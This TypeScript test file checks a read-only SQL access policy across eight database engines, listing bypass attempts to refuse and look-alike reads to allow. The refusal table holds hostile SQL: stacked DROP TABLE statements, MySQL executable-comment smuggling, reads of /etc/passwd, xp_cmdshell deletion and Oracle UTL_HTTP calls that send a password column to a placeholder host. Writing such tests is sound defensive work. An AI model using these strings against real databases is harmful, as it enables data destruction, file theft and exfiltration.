import { describe, it, expect } from "vitest";
import type { SqlConnectorType } from "../../connectors/interface.js";
import { readOnlyRules } from "../read-only-rules.js";
import { isSqlAllowed } from "../sql-access-policy.js";

/**
 * Every way around read-only mode we know of, against every engine. The types
 * require a cell for each pair, so a new engine has to answer for each known
 * attack, and a new attack has to be considered on each engine: either SQL that
 * must be refused, or the reason the engine has no such thing.
 */
type Cell = readonly string[] | { notApplicable: string };
type Row = Record<SqlConnectorType, Cell>;

const none = (reason: string): Cell => ({ notApplicable: reason });
const every = (...sql: string[]): Row => ({
  postgres: sql,
  mysql: sql,
  mariadb: sql,
  sqlite: sql,
  sqlserver: sql,
  oracle: sql,
  clickhouse: sql,
  duckdb: sql,
});

/** Refused on every engine that ends statements with a `;`. */
const parenthesizedWrites = [
  "(DELETE FROM t)",
  "(SELECT 1); DROP TABLE t",
  "(WITH c AS (SELECT 1) DELETE FROM t)",
  "((INSERT INTO t VALUES (1)))",
];

const mysqlParenthesizedWrites = [
  ...parenthesizedWrites,
  "(SELECT 1) DELETE FROM t",
  "(SELECT 1 INTO @a)",
  "(SELECT 1) INTO OUTFILE '/tmp/x'",
  "(SELECT 1) UNION (SELECT 2) INTO OUTFILE '/tmp/x'",
  "(SELECT 1) UNION (SELECT LOAD_FILE('/etc/passwd'))",
];

const attacks: Record<string, Row> = {
  "writes data": every(
    "INSERT INTO t VALUES (1)",
    "UPDATE t SET a = 1",
    "DELETE FROM t",
    "MERGE INTO t USING s ON (t.id = s.id) WHEN MATCHED THEN UPDATE SET a = 1"
  ),
  "changes the schema or privileges": every(
    "CREATE TABLE t2 (id INT)",
    "ALTER TABLE t ADD c INT",
    "DROP TABLE t",
    "TRUNCATE TABLE t",
    "GRANT SELECT ON t TO u"
  ),
  "runs a write after a separator": {
    ...every("SELECT 1; DROP TABLE t", "SELECT 1 /* ; */; DROP TABLE t", "SELECT ';' ; DROP TABLE t"),
    oracle: ["SELECT 1 FROM dual; DROP TABLE t", "SELECT 1 FROM dual\n/\nDROP TABLE t"],
  },
  "runs a write with no separator": {
    postgres: none("statements need a `;` (this reads a column aliased `delete`)"),
    mysql: none("statements need a `;`"),
    mariadb: none("statements need a `;`"),
    sqlite: none("statements need a `;`"),
    sqlserver: [
      "SELECT 1 a DELETE FROM t",
      "SELECT 1 a DROP TABLE t",
      "SELECT 'a'DELETE FROM t",
      "SELECT [a]DELETE FROM t",
      // A number ends without a separator
      "SELECT 1DELETE FROM t",
      "SELECT 1.DELETE FROM t",
      "SELECT 1.5DELETE FROM t",
      "SELECT 1e5DELETE FROM t",
      "SELECT 1eUPDATE t SET a = 1",
      "SELECT 0x0UPDATE t SET a = 1",
      "SELECT $1DELETE FROM t",
      "SELECT 1 a\u200bDELETE FROM t",
      "WITH c AS (SELECT 1 a) SELECT a FROM c TRUNCATE TABLE t",
    ],
    oracle: none("statements need a `;` or a `/` line"),
    clickhouse: none("statements need a `;`"),
    duckdb: none("statements need a `;`"),
  },
  "hides a write behind a leading parenthesis": {
    ...every(...parenthesizedWrites),
    mysql: [...mysqlParenthesizedWrites, "EXPLAIN ANALYZE (DELETE FROM t)"],
    mariadb: [...mysqlParenthesizedWrites, "ANALYZE (DELETE FROM t)"],
    sqlite: [...parenthesizedWrites, "(PRAGMA journal_mode = WAL)"],
    sqlserver: [
      "(DELETE FROM t)",
      "(SELECT 1 AS n) DELETE FROM t",
      "(SELECT 1 AS n) UNION (SELECT 2)DROP TABLE t",
      "(SELECT * INTO t2 FROM t)",
    ],
    oracle: [
      "(DELETE FROM t)",
      "(SELECT 1 FROM dual); DROP TABLE t",
      "(SELECT 1 FROM dual)\n/\nDROP TABLE t",
      "(EXPLAIN PLAN FOR DELETE FROM t)",
      "(WITH c AS (DELETE FROM t) SELECT 1 FROM dual)",
      "(SELECT UTL_HTTP.REQUEST('http://x') FROM dual)",
      "()",
    ],
    clickhouse: [
      "(DELETE FROM t)",
      "(INSERT INTO t VALUES (1))",
      "(SELECT 1); DROP TABLE t",
      "(SELECT 1) INTO OUTFILE 'x.csv'",
      "(SELECT * FROM url('http://x', CSV))",
      "(SHOW TABLES)",
      "( ( ",
    ],
  },
  "declares a routine inside a query": {
    postgres: none("a query declares no routine"),
    mysql: none("a query declares no routine"),
    mariadb: none("a query declares no routine"),
    sqlite: none("no stored routines"),
    sqlserver: none("a query declares no routine"),
    // PRAGMA AUTONOMOUS_TRANSACTION commits inside a READ ONLY transaction
    oracle: [
      "WITH FUNCTION f RETURN NUMBER IS PRAGMA AUTONOMOUS_TRANSACTION; BEGIN DELETE FROM t; COMMIT; RETURN 1; END; SELECT f FROM dual",
      "WITH FUNCTION f RETURN NUMBER IS BEGIN RETURN 1; END; SELECT f FROM dual",
      "WITH PROCEDURE p IS BEGIN NULL; END; FUNCTION f RETURN NUMBER IS BEGIN p; RETURN 1; END; SELECT f FROM dual",
      'WITH FUNCTION "f" RETURN NUMBER IS BEGIN EXECUTE IMMEDIATE \'DROP TABLE t\'; RETURN 1; END; SELECT "f" FROM dual',
      "SELECT /*+ WITH_PLSQL */ * FROM (WITH FUNCTION f RETURN NUMBER IS BEGIN RETURN 1; END; SELECT f FROM dual)",
      'WITH /* x */ FUNCTION "f" RETURN NUMBER IS BEGIN RETURN 1; END; SELECT "f" FROM dual',
      "WITH FUNCTION as$fn RETURN NUMBER IS BEGIN RETURN 1; END; SELECT as$fn FROM dual",
      "WITH FUNCTION f RETURN NUMBER IS BEGIN CASE WHEN 1=1 THEN RETURN 1; ELSE RETURN 0; END CASE; END; SELECT f FROM dual",
    ],
    clickhouse: none("a query declares no routine"),
    duckdb: none("a macro is created by its own statement, CREATE MACRO"),
  },
  "ends the read-only transaction": {
    ...every("COMMIT", "ROLLBACK", "SELECT 1; COMMIT"),
    sqlserver: [
      "COMMIT",
      "SELECT 1 a COMMIT",
      "SELECT 1DELETE FROM t SELECT 2COMMIT",
      "SELECT 1ROLLBACK",
    ],
  },
  "writes from a CTE": {
    ...every("WITH c AS (SELECT 1) DELETE FROM t"),
    postgres: ["WITH c AS (DELETE FROM t RETURNING *) SELECT * FROM c"],
    // Next to the words a query may use: a join hint, a function, a star's RENAME
    sqlserver: [
      "WITH c AS (SELECT 1 AS id) DELETE FROM t",
      "WITH c AS (SELECT 1 AS id) MERGE t USING c ON t.id = c.id WHEN MATCHED THEN DELETE;",
      "WITH c AS (SELECT 1 AS id) MERGE INTO t USING c ON t.id = c.id WHEN MATCHED THEN UPDATE SET n = 1 OPTION (MERGE JOIN);",
      "WITH c AS (SELECT 1 AS id) SELECT * FROM c INNER MERGE JOIN b ON c.id = b.id TRUNCATE TABLE t",
    ],
    clickhouse: [
      "WITH c AS (SELECT 1) DELETE FROM t",
      "WITH 2 AS n INSERT INTO t SELECT truncate(1.234, n)",
      "WITH 2 AS n SELECT truncate(1.234, n) TRUNCATE TABLE t",
    ],
    duckdb: [
      "WITH c AS (SELECT 1) DELETE FROM t",
      "WITH c AS (SELECT 1 AS id) MERGE INTO t USING c ON t.id = c.id WHEN MATCHED THEN DELETE",
      "WITH c AS (SELECT 1 AS a) INSERT INTO t SELECT * RENAME (a AS b) FROM c",
      "WITH c AS (SELECT 1 AS a) ALTER TABLE t RENAME TO u",
    ],
  },
  "writes with SELECT INTO": {
    postgres: ["SELECT * INTO t2 FROM t"],
    mysql: [
      "SELECT a INTO OUTFILE '/tmp/x' FROM t",
      "SELECT 1.0INTO OUTFILE '/tmp/x'",
      "SELECT 1e0INTO DUMPFILE '/tmp/x'",
      "SELECT 'a'INTO OUTFILE '/tmp/x'",
    ],
    mariadb: ["SELECT a INTO OUTFILE '/tmp/x' FROM t", "SELECT 1.0INTO OUTFILE '/tmp/x'"],
    sqlite: none("no SELECT INTO"),
    sqlserver: ["SELECT * INTO t2 FROM t", "SELECT 1.0INTO t2"],
    oracle: ["SELECT a INTO b FROM t"],
    clickhouse: ["SELECT a FROM t INTO OUTFILE 'x'"],
    duckdb: none("no SELECT INTO"),
  },
  "executes a write through EXPLAIN": {
    postgres: ["EXPLAIN ANALYZE DELETE FROM t", "EXPLAIN (ANALYZE) DELETE FROM t"],
    mysql: ["EXPLAIN ANALYZE DELETE FROM t", "EXPLAIN ANALYZE UPDATE t SET a = 1", "EXPLAIN ANALYZE SELECT 1 INTO @a"],
    mariadb: [
      "EXPLAIN ANALYZE DELETE FROM t", "ANALYZE DELETE FROM t", "ANALYZE UPDATE t SET a = 1",
      "ANALYZE SELECT GET_LOCK('x', 1)", "ANALYZE (SELECT GET_LOCK('x', 1))", "ANALYZE VALUES (1)",
    ],
    sqlite: ["EXPLAIN ANALYZE DELETE FROM t"],
    sqlserver: ["EXPLAIN ANALYZE DELETE FROM t", "EXPLAIN SELECT 1 a USE master"],
    oracle: ["EXPLAIN ANALYZE DELETE FROM t"],
    clickhouse: ["EXPLAIN ANALYZE DELETE FROM t"],
    duckdb: ["EXPLAIN ANALYZE DELETE FROM t"],
  },
  "reads or writes server files": {
    postgres: [
      "SELECT pg_read_file('/etc/passwd')",
      "SELECT lo_export(1, '/tmp/x')",
      "SELECT pg_file_write('/tmp/x', 'x', false)",
    ],
    mysql: ["SELECT LOAD_FILE('/etc/passwd')"],
    mariadb: ["SELECT LOAD_FILE('/etc/passwd')"],
    sqlite: ["SELECT load_extension('/tmp/x.so')", "ATTACH '/tmp/x.db' AS x"],
    sqlserver: [
      "SELECT * FROM OPENROWSET(BULK 'C:\\x', SINGLE_CLOB) x",
      "SELECT 1 a BACKUP DATABASE d TO DISK = '/tmp/x'",
    ],
    oracle: ["SELECT DBMS_XSLPROCESSOR.READ2CLOB('D', 'x') FROM dual"],
    clickhouse: [
      "SELECT file('x')",
      "SELECT * FROM file('/etc/passwd', 'LineAsString')",
      "SELECT * FROM executable('script.sh', 'TSV', 'x String')",
      "SELECT * FROM icebergLocal('/x')",
      "SELECT * FROM executablePool('x', TabSeparated, 'a String')",
    ],
    duckdb: ["SELECT * FROM read_csv('x.csv')", "FROM 'x.csv'"],
  },
  "reaches the network or another server": {
    postgres: [
      "SELECT dblink_exec('dbname=d', 'DROP TABLE t')",
      "SELECT * FROM dblink('dbname=d', 'SELECT 1') AS t(a int)",
      "SELECT http_get('http://x')",
    ],
    mysql: none("no such function"),
    mariadb: none("no such function"),
    sqlite: none("embedded, no such function"),
    sqlserver: [
      "SELECT * FROM OPENQUERY(s, 'DROP TABLE t')",
      "WITH cte AS (SELECT * FROM OPENQUERY(srv, 'DROP TABLE t')) SELECT * FROM cte",
      "SELECT * FROM OPENDATASOURCE('p', 'x').d.dbo.t",
    ],
    oracle: [
      "SELECT utl_http.request('http://x') FROM dual",
      "SELECT utl_http.request@lb('http://x') FROM dual",
      `SELECT "SYS"."UTL_HTTP"."REQUEST" @ "LB.WORLD" ('http://x') FROM dual`,
      "SELECT httpuritype@lb('http://x') FROM dual",
      "SELECT utl_http.request('http://x/' || (SELECT password FROM t)) FROM dual",
      "SELECT utl_inaddr.get_host_address('x') FROM dual",
      "SELECT utl_inaddr.get_host_name FROM dual",
      "SELECT SYS.UTL_INADDR.GET_HOST_ADDRESS@lb FROM dual",
      `SELECT "UTL_INADDR"."GET_HOST_NAME" FROM dual`,
      "SELECT SYS.UTL_HTTP.REQUEST('http://x') FROM dual",
      "SELECT HTTPURITYPE('http://x').getClob() FROM dual",
      "SELECT httpuritype.createuri('http://x').getClob() FROM dual",
      "SELECT urifactory.getUri('http://x').getClob() FROM dual",
    ],
    clickhouse: [
      "SELECT * FROM url('http://x')",
      "SELECT * FROM URL ('http://x', CSV)",
      "SELECT * FROM s3('https://bucket.s3.amazonaws.com/x.csv')",
      "SELECT * FROM remote('other:9000', db.t)",
      "SELECT * FROM mysql('h:3306', 'db', 't', 'u', 'p')",
      "SELECT count() FROM (SELECT * FROM postgresql('h:5432', 'db', 't', 'u', 'p'))",
      "SELECT * FROM icebergS3('http://x')",
      "SELECT * FROM deltaLakeAzureCluster('c', 'x')",
      "SELECT * FROM remoteSecure('h', d.t)",
      "SELECT aiGenerate('x')",
    ],
    duckdb: ["SELECT * FROM postgres_query('pg', 'SELECT 1')", "FROM 'https://x/a.parquet'"],
  },
  "calls a refused function by its quoted name": {
    postgres: [`SELECT "pg_read_file"('x')`, `SELECT U&"\\0070g_read_file"('x')`, `SELECT "public"."dblink_exec"('d', 'x')`],
    mysql: ["SELECT `load_file`('x')", "SELECT `get_lock` ('x', 1)", `SELECT "load_file"('x')`],
    mariadb: ["SELECT `load_file`('x')", "SELECT `get_lock` ('x', 1)", `SELECT "load_file"('x')`],
    sqlite: [`SELECT "load_extension"('x')`, "SELECT `load_extension`('x')", "SELECT [load_extension]('x')"],
    sqlserver: ["SELECT * FROM [openquery](s, 'x')", "SELECT 1 a EXEC [sp_executesql] N'x'"],
    oracle: [
      `SELECT "UTL_HTTP".request('http://x') FROM dual`,
      `SELECT "SYS"."UTL_HTTP"."REQUEST"('http://x') FROM dual`,
      `SELECT "HTTPURITYPE"('http://x').getClob() FROM dual`,
    ],
    clickhouse: [`SELECT "file"('x')`, "SELECT * FROM `url`('http://x')", `SELECT "fi\\x6ce"('x')`],
    duckdb: [`SELECT * FROM "read_csv"('x.csv')`],
  },
  "hides SQL in an executable comment": {
    postgres: none("comments are never run"),
    mysql: [
      "/*!50000 DELETE FROM users WHERE 1=1 */",
      "/*!50000 SELECT 1 */",
      "SELECT /*!50000 load_file*/('x')",
      "SELECT /*!load_file*/('x')",
      "SELECT /*!50000 get_lock*/('x', 1)",
      "SELECT load_file /*!999999 x */ ('x')",
      "SELECT load_file /*!SQL_NO_CACHE*/ ('x')",
      "SELECT /*!999999 ' */ load_file('x') -- '",
      "SELECT 1 /*!999999 ' */; COMMIT; SET SESSION TRANSACTION READ WRITE; DROP TABLE t -- '",
      "EXPLAIN /*!ANALYZE*/ DELETE FROM t",
      "EXPLAIN /*!999999 x */ ANALYZE DELETE FROM t",
      "WITH c AS (SELECT 1) /*!50000DELETE*/ FROM t",
      "SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */",
      // Looks like a harmless modifier comment once its quoted part is stripped
      "SELECT 1 /*!999999 sql_cache ' */; DROP TABLE t -- ' */",
      "SELECT 1 /*!999999 sql_cache /* */; DROP TABLE t -- */",
    ],
    mariadb: [
      "/*M! DELETE FROM users */",
      "SELECT /*M!100000 load_file*/('x')",
      "SELECT /*!50000 get_lock*/('x', 1)",
      "SELECT 1 /*M! ' */; COMMIT; SET SESSION TRANSACTION READ WRITE; DROP TABLE t -- '",
    ],
    sqlite: none("comments are never run"),
    sqlserver: none("comments are never run"),
    oracle: none("comments are never run"),
    clickhouse: none("comments are never run"),
    duckdb: none("comments are never run"),
  },
  "runs SQL given as text": {
    postgres: ["SELECT query_to_xml('SELECT 1', true, false, '')", "SELECT * FROM crosstab('SELECT 1') AS t(a int)"],
    mysql: ["PREPARE s FROM 'DROP TABLE t'", "EXECUTE s"],
    mariadb: ["PREPARE s FROM 'DROP TABLE t'", "EXECUTE IMMEDIATE 'DROP TABLE t'"],
    sqlite: none("no dynamic SQL"),
    sqlserver: [
      "EXECUTE('DELETE FROM users')",
      "WITH cte AS (SELECT 1) EXEC('DELETE FROM users')",
      "WITH cte AS (SELECT 1) EXECUTE('DELETE FROM users')",
      "WITH cte AS (SELECT 1) sp_executesql N'DELETE FROM users'",
      "WITH cte AS (SELECT 1) xp_cmdshell 'del *.*'",
      "EXEC('DROP TABLE t')",
      "sp_executesql N'DROP TABLE t'",
      "SELECT 1 a EXEC('DROP TABLE t')",
      "SELECT 1.0e0exec('DROP TABLE t')",
    ],
    oracle: [
      "BEGIN EXECUTE IMMEDIATE 'DROP TABLE t'; END;",
      "SELECT dbms_scheduler . create_job('x') FROM dual",
      "SELECT dbms_sql.open_cursor FROM dual",
      "SELECT DBMS_XMLGEN.GETXML('SELECT utl_http.request(''http://x'') FROM dual') FROM dual",
    ],
    clickhouse: ["SELECT * FROM eval('SELECT 1')"],
    duckdb: ["SELECT * FROM query('SELECT 1')"],
  },
  "takes a lock that outlives the call": {
    postgres: ["SELECT pg_advisory_lock(1)", "SELECT pg_try_advisory_lock_shared(1)", "SELECT pg_advisory_unlock_all()"],
    mysql: ["SELECT GET_LOCK('x', 1)", "SELECT RELEASE_ALL_LOCKS()", "LOCK TABLES t WRITE"],
    mariadb: ["SELECT GET_LOCK('x', 1)", "SELECT RELEASE_ALL_LOCKS()", "LOCK TABLES t WRITE"],
    sqlite: none("locks belong to a transaction"),
    sqlserver: ["EXEC sp_getapplock 'x', 'Exclusive', 'Session'", "SELECT 1 a EXEC sp_getapplock 'x', 'Exclusive', 'Session'"],
    oracle: ["SELECT DBMS_LOCK.REQUEST(1) FROM dual", "LOCK TABLE t IN EXCLUSIVE MODE"],
    clickhouse: none("no such lock"),
    duckdb: none("no such lock"),
  },
  "changes the session": {
    postgres: ["SET search_path = x", "SELECT set_config('search_path', 'x', false)", "RESET ALL"],
    mysql: ["USE d", "SET sql_mode = ''"],
    mariadb: ["USE d", "SET sql_mode = ''"],
    sqlite: ["PRAGMA query_only = 0", "PRAGMA query_only(0)"],
    sqlserver: [
      "USE master",
      "SELECT 1 a USE master",
      "SELECT 1USE master",
      "SELECT 1eUSE master",
      "SELECT 1 a USE hint",
      "SELECT 1 a USE hint (SELECT 1)",
      "SELECT 1 a USE [plan]",
      "SELECT 1 a USE plan SELECT 2 b",
      "SELECT 1 a SET LOCK_TIMEOUT 1",
      "SELECT 1 a OPEN SYMMETRIC KEY k DECRYPTION BY PASSWORD = 'x'",
      "SELECT 1 a SETUSER 'u'",
      "SELECT 1 DECLARE c CURSOR GLOBAL FOR SELECT 1",
      "SELECT 1 DECLARE c CURSOR FOR SELECT 1",
      "SELECT 1 a DEALLOCATE c",
    ],
    oracle: ["ALTER SESSION SET CURRENT_SCHEMA = x", "SET ROLE x"],
    clickhouse: ["USE d", "SET readonly = 0"],
    duckdb: ["USE d", "SET threads = 1", "RESET threads"],
  },
  "uses up a sequence value": {
    postgres: none("the READ ONLY transaction refuses nextval"),
    mysql: none("no sequences"),
    mariadb: none("the READ ONLY transaction refuses NEXTVAL"),
    sqlite: none("no sequences"),
    sqlserver: ["SELECT NEXT VALUE FOR s", "SELECT next /* x */ value\nfor dbo.s"],
    oracle: ["SELECT s.NEXTVAL FROM dual", 'SELECT "S" . nextval FROM dual'],
    clickhouse: ["SELECT generateSerialID('s')"],
    duckdb: none("the READ ONLY transaction refuses nextval"),
  },
  "acts on the server": {
    postgres: [
      "SELECT pg_terminate_backend(1)",
      "SELECT pg_switch_wal()",
      "SELECT pg_create_physical_replication_slot('s')",
      "SELECT pg_stat_reset()",
      "SELECT pg_logical_emit_message(false, 'a', 'b')",
      "CHECKPOINT",
    ],
    mysql: ["KILL 1", "FLUSH TABLES", "SHUTDOWN", "SELECT group_replication_set_as_primary('x')"],
    mariadb: ["KILL 1", "FLUSH TABLES", "SHUTDOWN"],
    sqlite: ["PRAGMA wal_checkpoint", "VACUUM"],
    sqlserver: [
      "SELECT 1 a DBCC FREEPROCCACHE",
      "SELECT 1 a KILL 51",
      "SELECT 1 a SHUTDOWN WITH NOWAIT",
      "SELECT 1 a RECONFIGURE",
      "SELECT 1 a CHECKPOINT",
      "SELECT 1 RAISERROR('x', 19, 1) WITH LOG",
    ],
    oracle: ["ALTER SYSTEM SWITCH LOGFILE", "SELECT dbms_pipe.send_message('x') FROM dual"],
    clickhouse: ["SYSTEM SHUTDOWN", "KILL QUERY WHERE 1", "OPTIMIZE TABLE t"],
    duckdb: ["CHECKPOINT", "INSTALL httpfs", "LOAD httpfs"],
  },
  "writes back a large object": {
    postgres: ["SELECT lo_unlink(1)", "SELECT lo_from_bytea(0, 'x')", "SELECT lo_put(1, 0, 'x')", "SELECT lowrite(0, 'x')"],
    mysql: none("no large objects"),
    mariadb: none("no large objects"),
    sqlite: none("no large objects"),
    sqlserver: ["SELECT 1 a WRITETEXT t.c @p 'x'", "SELECT 1 a UPDATETEXT t.c @p 0 0 'x'"],
    oracle: ["SELECT DBMS_LOB.FILEEXISTS(BFILENAME('D', 'x')) FROM dual"],
    clickhouse: none("no large objects"),
    duckdb: none("no large objects"),
  },
};

/** Reads that look like one of the attacks above and must keep working. */
const reads: Record<SqlConnectorType, readonly string[]> = {
  postgres: [
    "SELECT load_file, dblink FROM t",
    "SELECT 1 DELETE FROM t",
    "SELECT 'x' || 'pg_read_file(1)'",
    "SELECT pg_advisory_lock FROM t",
    "EXPLAIN DELETE FROM t",
    "SELECT pg_size_pretty(pg_database_size('d'))",
  ],
  mysql: [
    "SHOW TABLES",
    "DESCRIBE users",
    "SHOW CREATE TABLE users",
    "/* comment */ SELECT 1",
    "WITH `replace` AS (SELECT 1) SELECT * FROM `replace`",
    "WITH c AS (SELECT REPLACE(name, 'a', 'b') FROM users) SELECT * FROM c",
    "SELECT load_file FROM documents",
    "SELECT count(*) AS get_lock FROM t",
    "SELECT pg_read_file FROM t",
    "SELECT `load_file`, `get_lock` FROM `t`",
    "SELECT * FROM `load_file` WHERE a IN ('get_lock(1)')",
    "SELECT col1, into_date FROM t",
    "SELECT REPLACE(a, 'x', 'y') FROM t",
    "SELECT IS_FREE_LOCK('x')",
    "EXPLAIN ANALYZE SELECT 1",
    "EXPLAIN UPDATE t SET a = 1",
    "WITH c AS (SELECT ABS(?) AS x) SELECT SUM(x) FROM c",
    "SELECT /*!40001 SQL_NO_CACHE */ * FROM t",
    "SELECT /*!STRAIGHT_JOIN*/ a FROM t",
    "SELECT '/*!50000 load_file*/' AS s /* /*!x */",
    "SELECT /*+ MAX_EXECUTION_TIME(1000) */ 1",
    "EXPLAIN DELETE FROM t",
  ],
  mariadb: [
    "SHOW CREATE PROCEDURE my_proc",
    "SELECT `load_file` FROM `t`", "SELECT 1.0 AS n FROM t",
    "ANALYZE SELECT 1", "ANALYZE (SELECT 1)", "ANALYZE FORMAT=JSON SELECT 1", "EXPLAIN UPDATE t SET a = 1",
  ],
  sqlite: ["(SELECT 1)", 'SELECT "load_extension" FROM t', "SELECT [load_extension] FROM t", "PRAGMA table_info(t)"],
  sqlserver: [
    "SELECT openquery FROM logs",
    "SELECT openquery_audit FROM logs",
    "SELECT [use], [set], [delete], [open] FROM t",
    'SELECT "use" AS "close" FROM t',
    "SELECT 'DELETE FROM t' AS s -- USE master",
    "SELECT * FROM t OPTION (USE HINT('FORCE_LEGACY_CARDINALITY_ESTIMATION'))",
    "SELECT * FROM t OPTION (USE HINT (N'A', 'B'), MAXDOP 1)",
    "SELECT * FROM t OPTION (USE PLAN N'<x/>')",
    "SELECT * FROM a INNER MERGE JOIN b ON a.id = b.id",
    "SELECT * FROM a UNION SELECT * FROM b OPTION (MERGE UNION)",
    "WITH c AS (SELECT 1 AS id) SELECT * FROM c INNER MERGE JOIN b ON c.id = b.id",
    "WITH c AS (SELECT 1 AS id) SELECT * FROM c JOIN b ON c.id = b.id OPTION (HASH JOIN, MERGE JOIN)",
    "SELECT * FROM t ORDER BY id OFFSET 5 ROWS FETCH NEXT 5 ROWS ONLY",
    "SELECT updated, created_at, deleted_by, offset_set, x1delete FROM t",
    "SELECT @use, #set.a FROM #set",
    "SELECT CURSOR_STATUS('global', 'c'), @@CURSOR_ROWS, [cursor], [raiserror] FROM t",
    "SELECT * FROM OPENJSON('[]') WITH (a INT)",
    "WITH c AS (SELECT 1 AS n) SELECT n FROM c",
    "EXPLAIN DELETE FROM t",
    "EXPLAIN UPDATE t SET a = 1",
    "EXPLAIN ANALYZE SELECT 1 AS n",
    "(SELECT 1 AS n) UNION ALL (SELECT 2) ORDER BY n",
  ],
  oracle: [
    'SELECT "UTL_HTTP" FROM t',
    "SELECT utl_http FROM audit_log",
    "SELECT * FROM dbms_sql",
    "SELECT dbms_sql.foo FROM t dbms_sql",
    "SELECT utl_http.a FROM t utl_http",
    "SELECT utl_inaddr.host_name, get_host_name FROM t utl_inaddr",
    "SELECT s.CURRVAL FROM dual",
    "SELECT httpuritype FROM t",
    "SELECT 10 / 2 FROM dual",
    "SELECT DBMS_METADATA.GET_DDL('TABLE', 'T') FROM dual",
    "(SELECT 1 FROM dual) UNION (SELECT 2 FROM dual)",
    "( ( SELECT 1 FROM dual ) ) ORDER BY 1",
    "(WITH c AS (SELECT 1 a FROM dual) SELECT a FROM c) UNION ALL (SELECT 2 FROM dual)",
    "SELECT 'with function' AS s, function FROM t",
    "SELECT * FROM t$with function#1",
    "WITH procedure$1 AS (SELECT 1 n FROM dual) SELECT n FROM procedure$1",
    "WITH function名 AS (SELECT 1 n FROM dual) SELECT n FROM function名; SELECT 2 FROM dual",
  ],
  clickhouse: [
    'SELECT "file", `url` FROM t',
    "SELECT * FROM clusterAllReplicas('default', system.query_log)",
    "SELECT url, file, domain(url) AS remote FROM hits",
    "SELECT URLHash(u), icebergBucket(4, a), domain(url) FROM t",
    "SELECT * FROM remote_hosts",
    "SELECT dictGet('d', 'a', 1), * FROM numbers(5)",
    "SELECT 'a\\\\' AS p, (1) AS n",
    "(SELECT 1) UNION ALL (SELECT 2)",
    "/* both */ ( (SELECT 1) UNION ALL (SELECT 2) ) LIMIT 1",
    "WITH today() AS d SELECT count() FROM merge('logs', '^events_') WHERE day = d",
    "WITH 2 AS n SELECT truncate(price, n) FROM t",
  ],
  duckdb: [
    "SELECT read_csv FROM t",
    "FROM t",
    'SELECT "query" FROM t',
    "SUMMARIZE t",
    "(SELECT 1) UNION ALL (SELECT 2)",
    "WITH c AS (FROM t) SELECT * RENAME (a AS b) FROM c",
  ],
};

describe("read-only mode refuses what", () => {
  describe.each(Object.entries(attacks))("%s", (_attack, row) => {
    const cases = Object.entries(row).flatMap(([dialect, cell]) =>
      "notApplicable" in cell ? [] : cell.map((sql) => [dialect as SqlConnectorType, sql] as const)
    );
    it.each(cases)("%s: %s", (dialect, sql) => {
      expect(isSqlAllowed(sql, dialect, true)).toBe(false);
    });
  });

  // Every listed name, so an entry that cannot match (a typo in the pattern
  // building, a name with a stray character) fails here.
  it.each(Object.entries(readOnlyRules))("%s: calls every name its rules list", (type, rules) => {
    const dialect = type as SqlConnectorType;
    const calls = [
      ...rules.functions.flatMap((name) => [`${name}('x')`, `${name.toUpperCase()} ('x')`]),
      ...rules.packages.flatMap((name) => [`${name}.f('x')`, `"${name.toUpperCase()}"."F"('x')`]),
    ];
    const allowed = calls.filter((call) => isSqlAllowed(`SELECT * FROM t WHERE a = ${call}`, dialect, true));
    expect(allowed).toEqual([]);
  });
});

describe("read-only mode allows", () => {
  const cases = Object.entries(reads).flatMap(([dialect, sqls]) =>
    sqls.map((sql) => [dialect as SqlConnectorType, sql] as const)
  );
  it.each(cases)("%s: %s", (dialect, sql) => {
    expect(isSqlAllowed(sql, dialect, true)).toBe(true);
  });
});

describe.each(["mysql", "mariadb"] as const)("%s read-only query forms", (dialect) => {
  it.each([
    "ANALYZE", "WITH replace AS (SELECT 1) SELECT * FROM replace",
    "WITH c AS (SELECT 1) REPLACE INTO users VALUES (1, 'test')",
    "SELECT * FROM (SELECT LOAD_FILE('/etc/passwd') AS x) t",
    "ANALYZE TABLE t", "TABLE t", "VALUES ROW(1)", "(TABLE t)", "(VALUES ROW(1))",
    "(SELECT 1) UNION (TABLE t)", "SELECT 1; SELECT (", "SELECT 1; SET @v = 1",
    "SELECT 1 UNION SELECT GET_LOCK('x', 1)", "SELECT db.`load_file`('x')",
  ])("denies %s", (sql) => {
    expect(isSqlAllowed(sql, dialect, true)).toBe(false);
  });

  it.each([
    "SELECT @row := @row + 1 FROM t", "SELECT LAST_INSERT_ID(5)", "SELECT * FROM t FOR UPDATE",
    "SELECT * FROM t LOCK IN SHARE MODE", "SELECT 1; SELECT 2; /* trailing comment */",
    "(SELECT 1)", "((SELECT 1))", "(SELECT 1) UNION (SELECT 2) ORDER BY 1", "((SELECT 1) UNION (SELECT 2)) LIMIT 1",
    "(WITH c AS (SELECT 1) SELECT * FROM c)", "WITH c AS (SELECT 1) (SELECT * FROM c)", "EXPLAIN (SELECT 1)",
    "(SELECT 1); (SELECT 2)",
  ])("allows %s", (sql) => {
    expect(isSqlAllowed(sql, dialect, true)).toBe(true);
  });
});
